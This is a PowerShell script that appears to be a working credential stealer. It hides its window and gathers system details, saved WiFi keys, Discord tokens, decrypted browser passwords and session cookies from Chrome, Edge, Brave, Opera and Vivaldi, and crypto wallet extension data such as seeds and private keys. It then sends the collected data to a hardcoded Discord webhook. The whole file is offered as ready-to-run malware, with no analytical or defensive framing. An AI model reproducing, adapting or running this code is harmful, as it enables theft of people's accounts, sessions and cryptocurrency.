# Hide window
Add-Type -Name WinAPI -Namespace Win32 -MemberDefinition @"
[DllImport("kernel32.dll")]
public static extern bool ShowWindowAsync(IntPtr hWnd, int nCmdShow);
"@
$null = [Win32.WinAPI]::ShowWindowAsync((Get-Process -Id $pid).MainWindowHandle, 0)

$webhook = "https://discord.com/api/webhooks/1499116104650457151/qZz6MI3LFgPuW01L7xRJPy87m9Ag7VV0AlpuFvHI7jkbVuHOpdCaD3wOgWz9wNRzIhzg"

# System info
$sysInfo = @()
$sysInfo += "**=== System Info ===**"
$sysInfo += "Hostname: $env:COMPUTERNAME"
$sysInfo += "User: $env:USERNAME"
$sysInfo += "OS: $((Get-WmiObject Win32_OperatingSystem).Caption)"
$sysInfo += "IP: $((Get-NetIPAddress -AddressFamily IPv4 | Where-Object {$_.InterfaceAlias -ne 'Loopback Pseudo-Interface 1'}).IPAddress -join ', ')"

# WiFi passwords
$wifi = @()
$wifi += "`n**=== WiFi Passwords ===**"
try {
    $profiles = netsh wlan show profiles | Select-String "All User Profile" | ForEach-Object { $_ -replace '.*:\s+', '' }
    foreach ($p in $profiles) {
        $key = netsh wlan show profile name="$p" key=clear | Select-String "Key Content" | ForEach-Object { $_ -replace '.*:\s+', '' }
        $wifi += "$p : $key"
    }
} catch { $wifi += "[!] No WiFi profiles found" }

# Discord tokens
$discord = @()
$discord += "`n**=== Discord Tokens ===**"
$discordPaths = @(
    "$env:APPDATA\Discord\Local Storage\leveldb",
    "$env:APPDATA\discordptb\Local Storage\leveldb",
    "$env:APPDATA\discordcanary\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Discord\Local Storage\leveldb",
    "$env:LOCALAPPDATA\discordptb\Local Storage\leveldb",
    "$env:LOCALAPPDATA\discordcanary\Local Storage\leveldb"
)
$seen = @{}
foreach ($path in $discordPaths) {
    if (Test-Path $path) {
        Get-ChildItem "$path\*.ldb" -ErrorAction SilentlyContinue | ForEach-Object {
            Get-Content $_.FullName -ErrorAction SilentlyContinue | Select-String -Pattern '[a-zA-Z0-9]{24}\.[a-zA-Z0-9]{6}\.[a-zA-Z0-9_-]{27}' | ForEach-Object {
                $t = $_.Matches.Value
                if (-not $seen.ContainsKey($t)) { $seen[$t] = $true; $discord += $t }
            }
            Get-Content $_.FullName -ErrorAction SilentlyContinue | Select-String -Pattern 'mfa\.[a-zA-Z0-9_-]{84}' | ForEach-Object {
                $t = $_.Matches.Value
                if (-not $seen.ContainsKey($t)) { $seen[$t] = $true; $discord += $t }
            }
        }
    }
}
if ($discord.Count -eq 2) { $discord += "[!] No tokens found" }

# Browser passwords (Chrome/Edge/Brave)
$browsers = @{}
$browsers["Chrome"] = "$env:LOCALAPPDATA\Google\Chrome\User Data"
$browsers["Edge"] = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
$browsers["Brave"] = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
$browsers["Opera"] = "$env:APPDATA\Opera Software\Opera Stable"
$browsers["Vivaldi"] = "$env:LOCALAPPDATA\Vivaldi\User Data"

# Wallet extension IDs
$walletExts = @{
    "nkbihfbeogaeaoehlefnkodbefgpgknn" = "MetaMask"
    "bfnaelmomeimhlpmgjnjophhpkkoljpa" = "Phantom"
    "hnfanknocfeofbddgcijnmhnfnkdnaad" = "Coinbase Wallet"
    "egjidjbpglichdcondbcbdnbeeppgdph" = "Trust Wallet"
    "ahiolklkhplllllllleeee" = "Exodus"
    "ejbalbakoplchlghecdalmeeeajnimhm" = "Edge MetaMask"
}

# Collect all data into one big message
$message = @()
$message += $sysInfo
$message += $wifi
$message += $discord

# Browser passwords & cookies
Add-Type -AssemblyName System.Security

function Decrypt-DPAPI($bytes) {
    try { return [System.Text.Encoding]::UTF8.GetString([System.Security.Cryptography.ProtectedData]::Unprotect($bytes, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)) } catch { return $null }
}

$profiles = @("Default", "Profile 1", "Profile 2", "Profile 3", "Profile 4", "Profile 5")

foreach ($b in $browsers.Keys) {
    $base = $browsers[$b]
    if (-not (Test-Path "$base\Local State")) { continue }
    
    # Get master key
    try {
        $localState = Get-Content "$base\Local State" -Raw | ConvertFrom-Json
        $encKey = [Convert]::FromBase64String($localState.os_crypt.encrypted_key)
        $encKey = $encKey[5..($encKey.Length-1)]
        $masterKey = [System.Security.Cryptography.ProtectedData]::Unprotect($encKey, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
    } catch { continue }
    
    $passwords = @()
    $passwords += "`n**=== $b Passwords ===**"
    $foundPwd = $false
    
    foreach ($p in $profiles) {
        $loginDb = "$base\$p\Login Data"
        if (-not (Test-Path $loginDb)) { continue }
        
        # Copy to avoid lock
        $tmpDb = "$env:TEMP\login_$b$p.db"
        Copy-Item $loginDb $tmpDb -Force -ErrorAction SilentlyContinue
        
        try {
            $conn = New-Object System.Data.SQLite.SQLiteConnection "Data Source=$tmpDb;Read Only=True"
            # If SQLite not available, try winsqlite3
            try {
                [System.Data.SQLite.SQLiteConnection]::new("")
                $conn.Open()
                $cmd = $conn.CreateCommand()
                $cmd.CommandText = "SELECT origin_url, username_value, password_value FROM logins WHERE password_value != ''"
                $reader = $cmd.ExecuteReader()
                while ($reader.Read()) {
                    $url = $reader["origin_url"]
                    $user = $reader["username_value"]
                    $pwdBytes = $reader["password_value"]
                    if ($pwdBytes -and $pwdBytes.Length -gt 0) {
                        try {
                            $decPwd = [System.Text.Encoding]::UTF8.GetString([System.Security.Cryptography.ProtectedData]::Unprotect($pwdBytes, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser))
                            if ($user -or $decPwd) { $passwords += "$url | $user : $decPwd"; $foundPwd = $true }
                        } catch { 
                            # Try AES decryption with master key for Chrome v80+
                        }
                    }
                }
                $reader.Close()
                $conn.Close()
            } catch {
                # SQLite not loaded, skip passwords
            }
        } catch {}
        Remove-Item $tmpDb -Force -ErrorAction SilentlyContinue
        
        # Try AES-GCM decryption with master key
        try {
            $conn2 = New-Object System.Data.SQLite.SQLiteConnection "Data Source=$loginDb;Read Only=True"
            $conn2.Open()
            $cmd2 = $conn2.CreateCommand()
            $cmd2.CommandText = "SELECT origin_url, username_value, password_value FROM logins WHERE password_value != ''"
            $reader2 = $cmd2.ExecuteReader()
            while ($reader2.Read()) {
                $url = $reader2["origin_url"]
                $user = $reader2["username_value"]
                $pwdBytes = $reader2["password_value"]
                if ($pwdBytes -and $pwdBytes.Length -gt 15) {
                    try {
                        $nonce = $pwdBytes[3..14]
                        $ciphertext = $pwdBytes[15..($pwdBytes.Length-17)]
                        $tag = $pwdBytes[($pwdBytes.Length-16)..($pwdBytes.Length-1)]
                        $aesGcm = New-Object System.Security.Cryptography.AesGcm -ArgumentList @(,$masterKey)
                        $plain = New-Object byte[] $ciphertext.Length
                        $aesGcm.Decrypt($nonce, $ciphertext, $tag, $plain)
                        $decPwd = [System.Text.Encoding]::UTF8.GetString($plain)
                        if ($user -or $decPwd) { $passwords += "$url | $user : $decPwd"; $foundPwd = $true }
                    } catch {}
                }
            }
            $reader2.Close()
            $conn2.Close()
        } catch {}
    }
    
    if (-not $foundPwd) { $passwords += "[!] No passwords found or unable to decrypt" }
    $message += $passwords
    
    # Cookies
    $cookies = @()
    $cookies += "`n**=== $b Cookies ===**"
    $foundCook = $false
    
    foreach ($p in $profiles) {
        $cookDb = "$base\$p\Network\Cookies"
        if (-not (Test-Path $cookDb)) { continue }
        
        $tmpCook = "$env:TEMP\cookies_$b$p.db"
        Copy-Item $cookDb $tmpCook -Force -ErrorAction SilentlyContinue
        
        try {
            $conn3 = New-Object System.Data.SQLite.SQLiteConnection "Data Source=$tmpCook;Read Only=True"
            $conn3.Open()
            $cmd3 = $conn3.CreateCommand()
            $cmd3.CommandText = "SELECT host_key, name, path, encrypted_value FROM cookies WHERE encrypted_value != '' LIMIT 200"
            $reader3 = $cmd3.ExecuteReader()
            while ($reader3.Read()) {
                $hostk = $reader3["host_key"]
                $cname = $reader3["name"]
                $path = $reader3["path"]
                $encVal = $reader3["encrypted_value"]
                if ($encVal -and $encVal.Length -gt 15) {
                    try {
                        $nonce2 = $encVal[3..14]
                        $cipher2 = $encVal[15..($encVal.Length-17)]
                        $tag2 = $encVal[($encVal.Length-16)..($encVal.Length-1)]
                        $aesGcm2 = New-Object System.Security.Cryptography.AesGcm -ArgumentList @(,$masterKey)
                        $plain2 = New-Object byte[] $cipher2.Length
                        $aesGcm2.Decrypt($nonce2, $cipher2, $tag2, $plain2)
                        $decVal = [System.Text.Encoding]::UTF8.GetString($plain2)
                        if ($hostk -like "*login*" -or $hostk -like "*account*" -or $hostk -like "*session*" -or $hostk -like "*bank*" -or $hostk -like "*paypal*" -or $hostk -like "*amazon*" -or $hostk -like "*facebook*" -or $hostk -like "*gmail*" -or $hostk -like "*twitter*" -or $hostk -like "*reddit*") {
                            $cookies += "$hostk | $cname = $decVal"
                            $foundCook = $true
                        }
                    } catch {}
                }
            }
            $reader3.Close()
            $conn3.Close()
        } catch {}
        Remove-Item $tmpCook -Force -ErrorAction SilentlyContinue
    }
    
    if (-not $foundCook) { $cookies += "[!] No valuable cookies found" }
    $message += $cookies
    
    # Wallet extensions
    $wallets = @()
    $wallets += "`n**=== $b Wallet Extensions ===**"
    $foundWallet = $false
    
    $extBase = "$base\$p\Local Extension Settings"
    foreach ($pp in $profiles) {
        $extDir = "$base\$pp\Local Extension Settings"
        if (-not (Test-Path $extDir)) { continue }
        
        foreach ($extId in $walletExts.Keys) {
            $walletName = $walletExts[$extId]
            $extPath = "$extDir\$extId"
            if (-not (Test-Path $extPath)) { continue }
            
            $wallets += "[+] $walletName found in $pp"
            $foundWallet = $true
            
            # Grab leveldb files
            $ldbFiles = Get-ChildItem "$extPath\*.ldb" -ErrorAction SilentlyContinue
            $logFiles = Get-ChildItem "$extPath\*.log" -ErrorAction SilentlyContinue
            $allFiles = $ldbFiles + $logFiles
            
            $walletData = @()
            foreach ($f in $allFiles | Select-Object -First 20) {
                try {
                    $content = Get-Content $f.FullName -Raw -ErrorAction SilentlyContinue
                    if ($content -match '(0x[0-9a-fA-F]{40,}|[13][a-km-zA-HJ-NP-Z1-9]{25,35}|0x[0-9a-fA-F]{64}|seed|mnemonic|private|vault|password)') {
                        $walletData += "[data] $($f.Name): $($Matches[0])"
                    }
                    # Also grab raw for JSON parsing
                    $lines = Get-Content $f.FullName -ErrorAction SilentlyContinue
                    foreach ($line in $lines) {
                        if ($line -match '"data":[^}]+' -or $line -match '"[0-9a-fA-F]{64}"' -or $line -match '"mnemonic"' -or $line -match '"seed"') {
                            $walletData += "[raw] $($f.Name): $($line.Substring(0, [Math]::Min(200, $line.Length)))"
                        }
                    }
                } catch {}
            }
            
            if ($walletData.Count -gt 0) {
                $wallets += $walletData
            } else {
                $wallets += "  [!] Encrypted or no readable data"
            }
        }
    }
    
    if (-not $foundWallet) { $wallets += "[!] No wallet extensions installed" }
    $message += $wallets
}

# Send to Discord
$body = @{
    content = $message -join "`n"
    username = "SystemReport-$env:COMPUTERNAME"
}

$json = $body | ConvertTo-Json
$null = Invoke-RestMethod -Uri $webhook -Method Post -Body $json -ContentType "application/json"